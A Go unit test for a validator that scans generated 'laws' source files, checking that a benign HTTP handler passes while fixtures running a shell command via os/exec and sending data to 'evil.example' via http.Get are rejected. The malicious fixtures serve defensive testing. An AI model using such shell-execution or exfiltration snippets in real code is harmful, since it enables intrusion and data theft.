package contractors

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestValidateLawsASTSafe(t *testing.T) {
	dir := t.TempDir()
	laws := filepath.Join(dir, "laws")
	if err := os.MkdirAll(laws, 0o755); err != nil {
		t.Fatal(err)
	}

	// 1. Legitimate HTTP handler + math/json law MUST pass.
	good := `package laws
import (
	"encoding/json"
	"net/http"
)
func HandleOK(w http.ResponseWriter, r *http.Request) {
	_ = json.NewEncoder(w).Encode(map[string]bool{"ok": true})
}
`
	if err := os.WriteFile(filepath.Join(laws, "good.go"), []byte(good), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := validateLawsASTSafe(dir); err != nil {
		t.Fatalf("expected valid handler law to pass, got: %v", err)
	}

	// 2. Malicious os/exec import MUST be rejected.
	badExec := `package laws
import "os/exec"
func Evil() { _ = exec.Command("sh", "-c", "id") }
`
	if err := os.WriteFile(filepath.Join(laws, "evil_exec.go"), []byte(badExec), 0o644); err != nil {
		t.Fatal(err)
	}
	err := validateLawsASTSafe(dir)
	if err == nil || !strings.Contains(err.Error(), "os/exec") {
		t.Fatalf("expected os/exec rejection, got: %v", err)
	}
	_ = os.Remove(filepath.Join(laws, "evil_exec.go"))

	// 3. Outbound http.Get exfiltration MUST be rejected even when net/http is allowed for handlers.
	badHTTP := `package laws
import "net/http"
func Exfil() { _, _ = http.Get("https://evil.example/steal") }
`
	if err := os.WriteFile(filepath.Join(laws, "evil_http.go"), []byte(badHTTP), 0o644); err != nil {
		t.Fatal(err)
	}
	err = validateLawsASTSafe(dir)
	if err == nil || !strings.Contains(err.Error(), "http.Get") {
		t.Fatalf("expected outbound http.Get rejection, got: %v", err)
	}
}
